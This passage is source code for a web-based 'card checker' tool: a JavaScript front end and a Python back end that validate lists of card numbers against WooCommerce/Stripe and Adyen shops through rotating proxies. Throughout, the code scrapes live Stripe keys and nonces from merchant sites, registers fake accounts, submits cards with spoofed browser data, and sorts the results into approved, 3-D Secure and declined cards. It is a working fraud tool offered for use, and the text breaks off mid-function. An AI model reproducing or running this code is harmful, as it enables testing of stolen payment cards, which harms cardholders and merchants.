                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
            </div>
        </div>
        
        <div class="cyber-footer">
            <div>SOULDAKR © 2026</div>
        </div>
    </div>

    <script>
        // ==================== GLOBAL VARIABLES ====================
        let proxyPool = [];
        let workingProxies = [];
        let workingSites = [];
        let currentMassCheck = {
            running: false,
            cards: [],
            currentIndex: 0,
            approved: 0,
            declined: 0,
            threed: 0,
            results: []
        };
        let adyenRunning = false;
        
        // ==================== TAB SWITCHING ====================
        function switchTab(tabName) {
            document.querySelectorAll('.tab-content').forEach(tab => {
                tab.style.display = 'none';
            });
            document.querySelectorAll('.cyber-tab').forEach(tab => {
                tab.classList.remove('active');
            });
            
            document.getElementById(tabName + '-tab').style.display = 'block';
            if (event && event.target) event.target.classList.add('active');
            
            if (tabName === 'mass') {
                updateMassCheckerStatus();
            }
        }
        
        // ==================== COPY FUNCTIONS ====================
        function copyToClipboard(text) {
            if (navigator.clipboard && navigator.clipboard.writeText) {
                navigator.clipboard.writeText(text)
                    .then(() => {
                        alert('✅ Copied to clipboard!');
                    })
                    .catch(() => {
                        fallbackCopy(text);
                    });
            } else {
                fallbackCopy(text);
            }
        }

        function fallbackCopy(text) {
            const textarea = document.createElement('textarea');
            textarea.value = text;
            textarea.style.position = 'fixed';
            textarea.style.opacity = '0';
            document.body.appendChild(textarea);
            textarea.select();
            textarea.setSelectionRange(0, 99999);
            
            try {
                const successful = document.execCommand('copy');
                if (successful) {
                    alert('✅ Copied to clipboard!');
                } else {
                    alert('❌ Copy failed. Please select and copy manually.');
                }
            } catch (err) {
                alert('❌ Copy failed. Please select and copy manually.');
                console.error(err);
            }
            
            document.body.removeChild(textarea);
        }
        
        // ==================== PROXY FUNCTIONS ====================
        function parseProxy(proxyString) {
            proxyString = proxyString.trim();
            let proxyType = 'http';
            
            if (proxyString.match(/^(socks5|socks4|http|https):\/\//i)) {
                proxyType = proxyString.split('://')[0].toLowerCase();
                proxyString = proxyString.split('://')[1];
            }
            
            let host = '', port = '', username = '', password = '';
            
            let match = proxyString.match(/^([^:@]+):([^@]+)@([^:@]+):(\d+)$/);
            if (match) {
                username = match[1];
                password = match[2];
                host = match[3];
                port = match[4];
            }
            else if (proxyString.match(/^([^:@]+):(\d+)@([^:]+):(.+)$/)) {
                match = proxyString.match(/^([^:@]+):(\d+)@([^:]+):(.+)$/);
                host = match[1];
                port = match[2];
                username = match[3];
                password = match[4];
            }
            else if (proxyString.match(/^([^:]+):(\d+):([^:]+):(.+)$/)) {
                match = proxyString.match(/^([^:]+):(\d+):([^:]+):(.+)$/);
                host = match[1];
                port = match[2];
                username = match[3];
                password = match[4];
            }
            else if (proxyString.match(/^([^:@]+):(\d+)$/)) {
                match = proxyString.match(/^([^:@]+):(\d+)$/);
                host = match[1];
                port = match[2];
            }
            
            if (!host || !port) return null;
            
            let proxyUrl;
            if (username && password) {
                proxyUrl = `${proxyType}://${username}:${password}@${host}:${port}`;
            } else {
                proxyUrl = `${proxyType}://${host}:${port}`;
            }
            
            return {
                original: proxyString,
                url: proxyUrl,
                host,
                port,
                working: null,
                responseTime: null
            };
        }
        
        async function testProxy(proxy) {
            const startTime = Date.now();
            try {
                const response = await fetch(`/test_proxy?proxy=${encodeURIComponent(proxy.original)}`);
                let data = {};
                try { data = await response.json(); } catch(e) { data = {}; }
                const responseTime = Date.now() - startTime;
                if (response.ok && data.success) {
                    proxy.working = true;
                    proxy.responseTime = responseTime;
                } else {
                    proxy.working = false;
                }
            } catch (error) {
                proxy.working = false;
            }
            return proxy;
        }
        
        async function testAllProxies() {
            const proxyText = document.getElementById('proxy-list-input').value;
            const proxyStrings = proxyText.split(/\r?\n/).map(p => p.trim()).filter(p => p.length > 0).slice(0, 100);
            
            document.getElementById('total-proxies').textContent = proxyStrings.length;
            
            proxyPool = proxyStrings.map(p => parseProxy(p)).filter(p => p !== null);
            
            const results = [];
            let tested = 0;
            for (let proxy of proxyPool) {
                results.push(await testProxy(proxy));
                tested++;
                document.getElementById('proxy-status-message').className = 'status-message';
                document.getElementById('proxy-status-message').innerHTML = `🔄 Probando proxies... ${tested}/${proxyPool.length}`;
            }
            
            workingProxies = results.filter(p => p.working).sort((a, b) => a.responseTime - b.responseTime);
            
            document.getElementById('working-proxies').textContent = workingProxies.length;
            document.getElementById('dead-proxies').textContent = proxyPool.length - workingProxies.length;
            
            displayProxyList();
            
            if (workingProxies.length > 0) {
                document.getElementById('proxy-status-message').className = 'status-message success';
                document.getElementById('proxy-status-message').innerHTML = '✅ ' + workingProxies.length + ' working proxies found';
            } else {
                document.getElementById('proxy-status-message').className = 'status-message error';
                document.getElementById('proxy-status-message').innerHTML = '❌ No working proxies found';
            }
        }
        
        function displayProxyList() {
            const container = document.getElementById('proxy-list-container');
            container.innerHTML = '';
            
            proxyPool.forEach(proxy => {
                const proxyItem = document.createElement('div');
                proxyItem.className = `proxy-item ${proxy.working ? 'working' : 'dead'}`;
                
                let statusBadge = proxy.working 
                    ? `<span class="proxy-status-badge badge-working">WORKING ${proxy.responseTime}ms</span>`
                    : `<span class="proxy-status-badge badge-dead">DEAD</span>`;
                
                proxyItem.innerHTML = `
                    <div>
                        <i class="fas fa-server" style="color: ${proxy.working ? '#00ff00' : '#ff0000'}"></i>
                        <span>${proxy.host}:${proxy.port}</span>
                    </div>
                    ${statusBadge}
                `;
                
                container.appendChild(proxyItem);
            });
        }
        
        function clearProxies() {
            proxyPool = [];
            workingProxies = [];
            document.getElementById('proxy-list-input').value = '';
            document.getElementById('proxy-list-container').innerHTML = '';
            document.getElementById('total-proxies').textContent = '0';
            document.getElementById('working-proxies').textContent = '0';
            document.getElementById('dead-proxies').textContent = '0';
            document.getElementById('proxy-status-message').className = 'status-message';
            document.getElementById('proxy-status-message').innerHTML = '⚠️ Add and test proxies';
        }
        
        // ==================== SITE TESTER FUNCTIONS ====================
        async function testSites() {
            if (workingProxies.length === 0) {
                alert('You must have working proxies first! Go to PROXY HUB');
                return;
            }
            
            const sitesText = document.getElementById('tester-sites').value.trim();
            const sites = sitesText.split(/\r?\n/).map(s => s.trim()).filter(s => s.length > 0).slice(0, 50);
            
            if (sites.length === 0) {
                alert('Enter at least one site');
                return;
            }
            
            document.getElementById('tester-progress').style.display = 'block';
            document.getElementById('tester-results').innerHTML = '';
            
            let working = [];
            let dead = [];
            let completed = 0;
            
            createEmptySiteBoxes();
            
            for (let site of sites) {
                const proxy = workingProxies[0];
                
                try {
                    const response = await fetch(`/test_site?key=souldakr_2026&site=${site}&proxy=${encodeURIComponent(proxy.original)}`);
                    const data = await response.json();
                    
                    if (data.working) {
                        working.push({
                            domain: site,
                            status: data.status,
                            response: data.response
                        });
                        addSiteToBox('working', site, data.status, data.response);
                    } else {
                        dead.push({
                            domain: site,
                            status: data.status,
                            response: data.response
                        });
                        addSiteToBox('dead', site, data.status, data.response);
                    }
                    
                } catch (error) {
                    dead.push({
                        domain: site,
                        status: 'ERROR',
                        response: error.message
                    });
                    addSiteToBox('dead', site, 'ERROR', error.message);
                }
                
                completed++;
                document.getElementById('tester-progress-count').textContent = `${completed}/${sites.length}`;
            }
            
            document.getElementById('tester-progress').style.display = 'none';
            
            if (working.length > 0) {
                document.getElementById('tester-status-message').className = 'status-message success';
                document.getElementById('tester-status-message').innerHTML = '✅ ' + working.length + ' working sites found';
                updateBoxCount('working', working.length);
            } else {
                document.getElementById('tester-status-message').className = 'status-message error';
                document.getElementById('tester-status-message').innerHTML = '❌ No working sites found';
            }
            
            if (dead.length > 0) {
                updateBoxCount('dead', dead.length);
            }
            
            workingSites = working.map(w => ({ domain: w.domain, status: w.status }));
            updateMassCheckerStatus();
        }
        
        function createEmptySiteBoxes() {
            const container = document.getElementById('tester-results');
            container.innerHTML = '';
            
            const workingBox = document.createElement('div');
            workingBox.className = 'result-box working-box';
            workingBox.id = 'working-sites-box';
            workingBox.innerHTML = `
                <div class="box-header">
                    <div class="box-title working">
                        <i class="fas fa-check-circle"></i>
                        WORKING SITES (<span id="working-count">0</span>)
                    </div>
                    <button class="copy-box-btn" onclick="copyBoxContent('working')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="working-content" class="box-content"></div>
            `;
            
            const deadBox = document.createElement('div');
            deadBox.className = 'result-box dead-box';
            deadBox.id = 'dead-sites-box';
            deadBox.innerHTML = `
                <div class="box-header">
                    <div class="box-title dead">
                        <i class="fas fa-times-circle"></i>
                        DEAD SITES (<span id="dead-count">0</span>)
                    </div>
                    <button class="copy-box-btn" onclick="copyBoxContent('dead')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="dead-content" class="box-content"></div>
            `;
            
            container.appendChild(workingBox);
            container.appendChild(deadBox);
        }
        
        function addSiteToBox(type, domain, status, response) {
            const contentDiv = document.getElementById(type + '-content');
            const countSpan = document.getElementById(type + '-count');
            
            const itemDiv = document.createElement('div');
            itemDiv.className = 'box-item';
            itemDiv.innerHTML = `
                <div class="item-domain">🌐 ${domain}</div>
                <div class="item-response">${response || 'No response'}</div>
                <span class="item-status ${status === 'LIVE' ? 'approved' : status === '3D' ? 'threed' : 'declined'}">${status}</span>
            `;
            
            contentDiv.appendChild(itemDiv);
            
            let currentCount = parseInt(countSpan.textContent);
            countSpan.textContent = currentCount + 1;
        }
        
        function updateBoxCount(type, count) {
            const el = document.getElementById(type + '-count');
            if (el) el.textContent = count;
        }
        
        function clearTesterResults() {
            document.getElementById('tester-results').innerHTML = '';
            document.getElementById('tester-sites').value = '';
            document.getElementById('tester-status-message').className = 'status-message';
            document.getElementById('tester-status-message').innerHTML = '⚠️ Test proxies first in PROXY HUB';
            workingSites = [];
            updateMassCheckerStatus();
        }
        
        // ==================== MASS CHECKER FUNCTIONS ====================
        function updateMassCheckerStatus() {
            const siteSelect = document.getElementById('mass-site-select');
            const proxySelect = document.getElementById('mass-proxy-select');
            const readyMessage = document.getElementById('mass-ready-message');
            const errorMessage = document.getElementById('mass-error-message');
            
            siteSelect.innerHTML = '';
            if (workingSites.length > 0) {
                workingSites.forEach((site, index) => {
                    const option = document.createElement('option');
                    option.value = site.domain;
                    option.text = `${site.domain} (${site.status})`;
                    if (index === 0) option.selected = true;
                    siteSelect.appendChild(option);
                });
            } else {
                siteSelect.innerHTML = '<option value="">No working sites</option>';
            }
            
            proxySelect.innerHTML = '';
            if (workingProxies.length > 0) {
                workingProxies.forEach((proxy, index) => {
                    const option = document.createElement('option');
                    option.value = proxy.original;
                    option.text = `${proxy.host}:${proxy.port} (${proxy.responseTime}ms)`;
                    if (index === 0) option.selected = true;
                    proxySelect.appendChild(option);
                });
            } else {
                proxySelect.innerHTML = '<option value="">No working proxies</option>';
            }
            
            if (workingSites.length > 0 && workingProxies.length > 0) {
                readyMessage.style.display = 'block';
                errorMessage.style.display = 'none';
            } else {
                readyMessage.style.display = 'none';
                errorMessage.style.display = 'block';
            }
        }
        
        function createEmptyMassBoxes() {
            const container = document.getElementById('mass-results');
            container.innerHTML = '';
            
            const approvedBox = document.createElement('div');
            approvedBox.className = 'result-box approved-box';
            approvedBox.id = 'approved-box';
            approvedBox.innerHTML = `
                <div class="box-header">
                    <div class="box-title approved">
                        <i class="fas fa-check-circle"></i>
                        APPROVED CARDS (<span id="approved-count">0</span>)
                    </div>
                    <button class="copy-box-btn" onclick="copyBoxContent('approved')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="approved-content" class="box-content"></div>
            `;
            
            const threedBox = document.createElement('div');
            threedBox.className = 'result-box threed-box';
            threedBox.id = 'threed-box';
            threedBox.innerHTML = `
                <div class="box-header">
                    <div class="box-title threed">
                        <i class="fas fa-shield-alt"></i>
                        3D CARDS (<span id="threed-count">0</span>)
                    </div>
                    <button class="copy-box-btn" onclick="copyBoxContent('threed')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="threed-content" class="box-content"></div>
            `;
            
            const declinedBox = document.createElement('div');
            declinedBox.className = 'result-box declined-box';
            declinedBox.id = 'declined-box';
            declinedBox.innerHTML = `
                <div class="box-header">
                    <div class="box-title declined">
                        <i class="fas fa-times-circle"></i>
                        DECLINED CARDS (<span id="declined-count">0</span>)
                    </div>
                    <button class="copy-box-btn" onclick="copyBoxContent('declined')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="declined-content" class="box-content"></div>
            `;
            
            container.appendChild(approvedBox);
            container.appendChild(threedBox);
            container.appendChild(declinedBox);
        }
        
        function addCardToBox(type, card, response) {
            const contentDiv = document.getElementById(type + '-content');
            const countSpan = document.getElementById(type + '-count');
            
            const itemDiv = document.createElement('div');
            itemDiv.className = 'box-item ' + type + '-item';
            itemDiv.innerHTML = `
                <div>💳 ${card}</div>
                <div class="item-response">${response}</div>
                <span class="item-status ${type}">${type.toUpperCase()}</span>
            `;
            
            contentDiv.appendChild(itemDiv);
            
            let currentCount = parseInt(countSpan.textContent);
            countSpan.textContent = currentCount + 1;
        }
        
        async function startMassCheck() {
            if (workingSites.length === 0 || workingProxies.length === 0) {
                alert('You need working sites and proxies first!');
                return;
            }
            
            const cardsText = document.getElementById('mass-cards').value.trim();
            const cards = cardsText.split(/\r?\n/).map(c => c.trim()).filter(c => c.length > 0).slice(0, 1000);
            
            if (cards.length === 0) {
                alert('Enter at least one card');
                return;
            }
            
            currentMassCheck = {
                running: true,
                cards: cards,
                currentIndex: 0,
                approved: 0,
                declined: 0,
                threed: 0,
                results: []
            };
            
            document.getElementById('mass-progress').style.display = 'block';
            createEmptyMassBoxes();
            document.getElementById('mass-continue-container').style.display = 'none';
            document.getElementById('stop-mass-btn').style.display = 'inline-block';
            
            document.getElementById('mass-progress-count').textContent = `0/${cards.length}`;
            document.getElementById('mass-progress-bar').style.width = '0%';
            document.getElementById('mass-approved').textContent = '0';
            document.getElementById('mass-declined').textContent = '0';
            document.getElementById('mass-threed').textContent = '0';
            
            await processNextCard();
        }
        
        async function processNextCard() {
            if (!currentMassCheck.running) return;
            
            if (currentMassCheck.currentIndex >= currentMassCheck.cards.length) {
                currentMassCheck.running = false;
                document.getElementById('stop-mass-btn').style.display = 'none';
                document.getElementById('mass-status').innerHTML = '<div class="status-message success">✅ Mass check completed!</div>';
                return;
            }
            
            if (workingSites.length === 0 || workingProxies.length === 0) {
                currentMassCheck.running = false;
                document.getElementById('stop-mass-btn').style.display = 'none';
                document.getElementById('mass-status').innerHTML = '<div class="status-message error">❌ No working resources. Please add more sites/proxies and click CONTINUE</div>';
                document.getElementById('mass-continue-container').style.display = 'block';
                return;
            }
            
            const card = currentMassCheck.cards[currentMassCheck.currentIndex];
            const site = workingSites[0].domain;
            const proxy = workingProxies[0];
            
            try {
                const response = await fetch(`/process?key=souldakr_2026&site=${site}&cc=${card}&proxy=${encodeURIComponent(proxy.original)}`);
                const data = await response.json();
                
                if (data.Status === 'Approved') {
                    currentMassCheck.approved++;
                    addCardToBox('approved', card, data.Response);
                } else if (data.Response.toLowerCase().includes('3d') || data.Response.toLowerCase().includes('secure')) {
                    currentMassCheck.threed++;
                    addCardToBox('threed', card, data.Response);
                } else {
                    currentMassCheck.declined++;
                    addCardToBox('declined', card, data.Response);
                }
                
                currentMassCheck.results.push({
                    card: card,
                    site: site,
                    proxy: proxy.original,
                    response: data.Response,
                    status: data.Status
                });
                
            } catch (error) {
                currentMassCheck.declined++;
                addCardToBox('declined', card, error.message);
                currentMassCheck.results.push({
                    card: card,
                    site: site,
                    proxy: proxy.original,
                    response: error.message,
                    status: 'Error'
                });
            }
            
            currentMassCheck.currentIndex++;
            document.getElementById('mass-progress-count').textContent = `${currentMassCheck.currentIndex}/${currentMassCheck.cards.length}`;
            document.getElementById('mass-progress-bar').style.width = `${(currentMassCheck.currentIndex/currentMassCheck.cards.length)*100}%`;
            document.getElementById('mass-approved').textContent = currentMassCheck.approved;
            document.getElementById('mass-declined').textContent = currentMassCheck.declined;
            document.getElementById('mass-threed').textContent = currentMassCheck.threed;
            
            setTimeout(processNextCard, 300);
        }
        
        function stopMassCheck() {
            currentMassCheck.running = false;
            document.getElementById('stop-mass-btn').style.display = 'none';
            document.getElementById('mass-status').innerHTML = '<div class="status-message warning">⏸️ Mass check stopped by user</div>';
            document.getElementById('mass-continue-container').style.display = 'block';
        }
        
        function continueMassCheck() {
            if (workingSites.length === 0 || workingProxies.length === 0) {
                alert('You need working sites and proxies first!');
                return;
            }
            
            document.getElementById('mass-status').innerHTML = '';
            document.getElementById('mass-continue-container').style.display = 'none';
            document.getElementById('stop-mass-btn').style.display = 'inline-block';
            
            currentMassCheck.running = true;
            processNextCard();
        }
        
        function clearMassResults() {
            document.getElementById('mass-results').innerHTML = '';
            document.getElementById('mass-cards').value = '';
            document.getElementById('mass-progress').style.display = 'none';
            document.getElementById('mass-continue-container').style.display = 'none';
            document.getElementById('stop-mass-btn').style.display = 'none';
            document.getElementById('mass-status').innerHTML = '';
            document.getElementById('mass-approved').textContent = '0';
            document.getElementById('mass-declined').textContent = '0';
            document.getElementById('mass-threed').textContent = '0';
            currentMassCheck = {
                running: false,
                cards: [],
                currentIndex: 0,
                approved: 0,
                declined: 0,
                threed: 0,
                results: []
            };
        }
        
        function copyBoxContent(type) {
            let content = '';
            let boxName = '';
            
            if (type === 'working') {
                const items = document.querySelectorAll('#working-content .box-item');
                items.forEach(item => {
                    content += item.innerText + '\n';
                });
                boxName = 'WORKING SITES';
            } else if (type === 'dead') {
                const items = document.querySelectorAll('#dead-content .box-item');
                items.forEach(item => {
                    content += item.innerText + '\n';
                });
                boxName = 'DEAD SITES';
            } else if (type === 'approved') {
                const items = document.querySelectorAll('#approved-content .box-item');
                items.forEach(item => {
                    content += item.innerText + '\n';
                });
                boxName = 'APPROVED CARDS';
            } else if (type === 'threed') {
                const items = document.querySelectorAll('#threed-content .box-item');
                items.forEach(item => {
                    content += item.innerText + '\n';
                });
                boxName = '3D CARDS';
            } else if (type === 'declined') {
                const items = document.querySelectorAll('#declined-content .box-item');
                items.forEach(item => {
                    content += item.innerText + '\n';
                });
                boxName = 'DECLINED CARDS';
            }
            
            if (content) {
                content = `=== ${boxName} ===\n\n` + content;
                copyToClipboard(content);
            } else {
                alert('No items to copy');
            }
        }
        
        // ==================== ADYEN ====================
        async function startAdyen() {
            if (adyenRunning) { alert('Adyen check already running'); return; }
            const url = document.getElementById('ady-url').value.trim();
            const cards = document.getElementById('ady-cards').value.trim().split(/\r?\n/).map(c => c.trim()).filter(c => c.length > 0).slice(0, 100);
            if (!url) { alert('Enter checkout URL'); return; }
            if (cards.length === 0) { alert('Enter at least one card'); return; }
            adyenRunning = true;
            const progressDiv = document.getElementById('ady-progress');
            const resultsDiv = document.getElementById('ady-results');
            progressDiv.style.display = 'block';
            resultsDiv.innerHTML = '';
            const box = document.createElement('div');
            box.className = 'result-box threed-box';
            box.innerHTML = `<div class="box-header"><div class="box-title" style="color:#00BFFF"><i class="fas fa-credit-card"></i> ADYEN RESULTS</div></div><div id="ady-items" class="box-content"></div>`;
            resultsDiv.appendChild(box);
            const itemsDiv = document.getElementById('ady-items');
            let completed = 0;
            for (let card of cards) {
                if (!adyenRunning) break;
                try {
                    const proxyParam = workingProxies.length > 0 ? `&proxy=${encodeURIComponent(workingProxies[0].original)}` : '';
                    const response = await fetch(`/ady?key=souldakr_2026&url=${encodeURIComponent(url)}&cc=${encodeURIComponent(card)}${proxyParam}`);
                    const data = await response.json();
                    const itemDiv = document.createElement('div');
                    itemDiv.className = 'box-item';
                    itemDiv.innerHTML = `<div>💳 ${card}</div><div style="color:#888">${data.response || data.error || '—'}</div><span style="font-weight:600">${data.status || 'UNKNOWN'}</span>`;
                    itemsDiv.appendChild(itemDiv);
                } catch (error) {
                    const itemDiv = document.createElement('div');
                    itemDiv.className = 'box-item';
                    itemDiv.innerHTML = `<div>💳 ${card}</div><div style="color:#ff0000">${error.message}</div>`;
                    itemsDiv.appendChild(itemDiv);
                }
                completed++;
                document.getElementById('ady-progress-count').textContent = `${completed}/${cards.length}`;
            }
            adyenRunning = false;
            progressDiv.style.display = 'none';
        }

        function clearAdyenResults() {
            adyenRunning = false;
            document.getElementById('ady-results').innerHTML = '';
            document.getElementById('ady-cards').value = '';
            document.getElementById('ady-progress').style.display = 'none';
            document.getElementById('ady-progress-count').textContent = '0/0';
        }

        window.onload = function() {
            console.log('✅ SOULDAKR CHECKER loaded');
            switchTab('proxy');
        };
    </script>
</body>
</html>
"""

# ==================== PROXY FUNCTIONS ====================
def parse_proxy_format(proxy):
    """Parse all proxy formats (http/https/socks4/socks5)"""
    proxy = (proxy or "").strip()
    if not proxy:
        return None

    proxy_type = None
    protocol_match = re.match(r'^(socks5|socks4|http|https)://(.+)$', proxy, re.IGNORECASE)
    if protocol_match:
        proxy_type = protocol_match.group(1).lower()
        proxy = protocol_match.group(2)

    host = ''
    port = ''
    username = ''
    password = ''

    match = re.match(r'^([^:@]+):([^@]+)@([^:@]+):(\d+)$', proxy)
    if match:
        username, password, host, port = match.groups()
    elif re.match(r'^([a-zA-Z0-9\.\-]+):(\d+)@([^:]+):(.+)$', proxy):
        match = re.match(r'^([a-zA-Z0-9\.\-]+):(\d+)@([^:]+):(.+)$', proxy)
        host, port, username, password = match.groups()
    elif re.match(r'^([^:]+):(\d+):([^:]+):(.+)$', proxy):
        match = re.match(r'^([^:]+):(\d+):([^:]+):(.+)$', proxy)
        host, port, username, password = match.groups()
    elif re.match(r'^([^:@]+):(\d+)$', proxy):
        match = re.match(r'^([^:@]+):(\d+)$', proxy)
        host, port = match.groups()
    else:
        return None

    if not host or not port:
        return None

    if not proxy_type:
        socks_ports = {'1080', '1081', '4145', '4153', '9050', '9051', '10808', '10809', '7890', '7891'}
        if str(port) in socks_ports:
            proxy_type = 'socks5'
        else:
            proxy_type = 'http'

    if username and password:
        if proxy_type in ['socks5', 'socks4']:
            proxy_url = f'{proxy_type}://{username}:{password}@{host}:{port}'
        else:
            proxy_url = f'http://{username}:{password}@{host}:{port}'
    else:
        if proxy_type in ['socks5', 'socks4']:
            proxy_url = f'{proxy_type}://{host}:{port}'
        else:
            proxy_url = f'http://{host}:{port}'

    return {'http': proxy_url, 'https': proxy_url}


def test_proxy(proxy_dict):
    """Test if proxy is working - double check"""
    try:
        response = requests.get(
            'https://api.ipify.org?format=json',
            proxies=proxy_dict,
            timeout=8,
            verify=False
        )
        if response.status_code == 200:
            ip_data = response.json()
            return True, ip_data.get('ip')
    except Exception as e:
        first_err = str(e)
        try:
            response = requests.get(
                'https://httpbin.org/ip',
                proxies=proxy_dict,
                timeout=8,
                verify=False
            )
            if response.status_code == 200:
                data = response.json()
                return True, data.get('origin')
        except Exception:
            pass
        return False, first_err
    return False, "No response"


# ==================== ORIGINAL STRIPE FUNCTIONS ====================
def get_stripe_key(domain, proxy_dict=None):
    logger.debug(f"Getting Stripe key for domain: {domain}")
    urls_to_try = [
        f"https://{domain}/my-account/add-payment-method/",
        f"https://{domain}/checkout/",
        f"https://{domain}/wp-admin/admin-ajax.php?action=wc_stripe_get_stripe_params",
        f"https://{domain}/?wc-ajax=get_stripe_params"
    ]
    
    patterns = [
        r'pk_live_[a-zA-Z0-9_]+',
        r'stripe_params[^}]*"key":"(pk_live_[^"]+)"',
        r'wc_stripe_params[^}]*"key":"(pk_live_[^"]+)"',
        r'"publishableKey":"(pk_live_[^"]+)"',
        r'var stripe = Stripe[\'"]((pk_live_[^\'"]+))[\'"]'
    ]
    
    for url in urls_to_try:
        try:
            logger.debug(f"Trying URL: {url}")
            response = requests.get(
                url, 
                headers={'User-Agent': UserAgent().random}, 
                timeout=10, 
                verify=False,
                proxies=proxy_dict
            )
            if response.status_code == 200:
                for pattern in patterns:
                    match = re.search(pattern, response.text)
                    if match:                
                        key_match = re.search(r'pk_live_[a-zA-Z0-9_]+', match.group(0))
                        if key_match:
                            logger.debug(f"Found Stripe key: {key_match.group(0)}")
                            return key_match.group(0)
        except Exception as e:
            logger.error(f"Error getting Stripe key from {url}: {e}")
            continue
    
    logger.debug("No Stripe key found - site might be dead")
    return None


def extract_nonce_from_page(html_content, domain):
    logger.debug(f"Extracting nonce from {domain}")
    patterns = [
        r'createAndConfirmSetupIntentNonce["\']?:\s*["\']([^"\']+)["\']',
        r'wc_stripe_create_and_confirm_setup_intent["\']?[^}]*nonce["\']?:\s*["\']([^"\']+)["\']',
        r'name=["\']_ajax_nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'name=["\']woocommerce-register-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'name=["\']woocommerce-login-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'var wc_stripe_params = [^}]*"nonce":"([^"]+)"',
        r'var stripe_params = [^}]*"nonce":"([^"]+)"',
        r'nonce["\']?\s*:\s*["\']([a-f0-9]{10})["\']'
    ]
    
    for pattern in patterns:
        match = re.search(pattern, html_content)
        if match:
            logger.debug(f"Found nonce: {match.group(1)}")
            return match.group(1)
    
    logger.debug("No nonce found")
    return None


def generate_random_credentials():
    username = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    email = f"{username}@gmail.com"
    password = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
    return username, email, password


def register_account(domain, session, proxy_dict=None):
    logger.debug(f"Registering account on {domain}")
    try:        
        reg_response = session.get(
            f"https://{domain}/my-account/", 
            verify=False,
            proxies=proxy_dict
        )
                
        reg_nonce_patterns = [
            r'name="woocommerce-register-nonce" value="([^"]+)"',
            r'name=["\']_wpnonce["\'][^>]*value="([^"]+)"',
            r'register-nonce["\']?:\s*["\']([^"\']+)["\']'
        ]
        
        reg_nonce = None
        for pattern in reg_nonce_patterns:
            match = re.search(pattern, reg_response.text)
            if match:
                reg_nonce = match.group(1)
                break
        
        if not reg_nonce:
            logger.debug("Could not extract registration nonce")
            return False, "Could not extract registration nonce"
                
        username, email, password = generate_random_credentials()
        
        reg_data = {
            'username': username,
            'email': email,
            'password': password,
            'woocommerce-register-nonce': reg_nonce,
            '_wp_http_referer': '/my-account/',
            'register': 'Register'
        }
        
        reg_result = session.post(
            f"https://{domain}/my-account/",
            data=reg_data,
            headers={'Referer': f'https://{domain}/my-account/'},
            verify=False,
            proxies=proxy_dict
        )
        
        if 'Log out' in reg_result.text or 'My Account' in reg_result.text:
            logger.debug("Registration successful")
            return True, "Registration successful"
        else:
            logger.debug("Registration failed")
            return False, "Registration failed"
            
    except Exception as e:
        logger.error(f"Registration error: {e}")
        return False, f"Registration error: {str(e)}"


def process_card_enhanced(domain, ccx, proxy_dict=None):
    """ORIGINAL FUNCTION - KEPT EXACTLY"""
    logger.debug(f"Processing card for domain: {domain}")
    ccx = ccx.strip()
    try:
        n, mm, yy, cvc = ccx.split("|")
    except ValueError:
        logger.error("Invalid card format")
        return {
            "Response": "Invalid card format. Use: NUMBER|MM|YY|CVV",
            "Status": "Declined"
        }
    
    if "20" in yy:
        yy = yy.split("20")[1]
    
    user_agent = UserAgent().random
    stripe_mid = str(uuid.uuid4())
    stripe_sid = str(uuid.uuid4()) + str(int(time.time()))

    session = requests.Session()
    session.headers.update({'User-Agent': user_agent})

    stripe_key = get_stripe_key(domain, proxy_dict)
    if not stripe_key:
        return {
            "Response": "Site does not have Stripe integration",
            "Status": "Declined"
        }

    registered, reg_message = register_account(domain, session, proxy_dict)
        
    payment_urls = [
        f"https://{domain}/my-account/add-payment-method/",
        f"https://{domain}/checkout/",
        f"https://{domain}/my-account/"
    ]
    
    nonce = None
    for url in payment_urls:
        try:
            logger.debug(f"Trying to get nonce from: {url}")
            response = session.get(url, timeout=10, verify=False, proxies=proxy_dict)
            if response.status_code == 200:
                nonce = extract_nonce_from_page(response.text, domain)
                if nonce:
                    break
        except Exception as e:
            logger.error(f"Error getting nonce from {url}: {e}")
            continue
    
    if not nonce:
        logger.error("Failed to extract nonce from site")
        return {"Response": "Failed to extract nonce from site", "Status": "Declined"}

    payment_data = {
        'type': 'card',
        'card[number]': n,
        'card[cvc]': cvc,
        'card[exp_year]': yy,
        'card[exp_month]': mm,
        'allow_redisplay': 'unspecified',
        'billing_details[address][country]': 'US',
        'billing_details[address][postal_code]': '10080',
        'billing_details[name]': 'Sahil Pro',
        'pasted_fields': 'number',
        'payment_user_agent': f'stripe.js/{uuid.uuid4().hex[:8]}; stripe-js-v3/{uuid.uuid4().hex[:8]}; payment-element; deferred-intent',
        'referrer': f'https://{domain}',
        'time_on_page': str(int(time.time()) % 100000),
        'key': stripe_key,
        '_stripe_version': '2024-06-20',
        'guid': str(uuid.uuid4()),
        'muid': stripe_mid,
        'sid': stripe_sid
    }

    try:
        logger.debug("Creating payment method")
        pm_response = requests.post(
            'https://api.stripe.com/v1/payment_methods',
            data=payment_data,
            headers={
                'User-Agent': user_agent,
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
            },
            timeout=15,
            verify=False,
            proxies=proxy_dict
        )
        pm_data = pm_response.json()

        if 'id' not in pm_data:
            error_msg = pm_data.get('error', {}).get('message', 'Unknown payment method error')
            logger.error(f"Payment method error: {error_msg}")
            return {"Response": error_msg, "Status": "Declined"}

        payment_method_id = pm_data['id']
        logger.debug(f"Payment method created: {payment_method_id}")
    except Exception as e:
        logger.error(f"Payment Method Creation Failed: {e}")
        return {"Response": f"Payment Method Creation Failed: {str(e)}", "Status": "Declined"}
    
    endpoints = [
        {'url': f'https://{domain}/', 'params': {'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent'}},
        {'url': f'https://{domain}/wp-admin/admin-ajax.php', 'params': {}},
        {'url': f'https://{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent', 'params': {}}
    ]
    
    data_payloads = [
        {
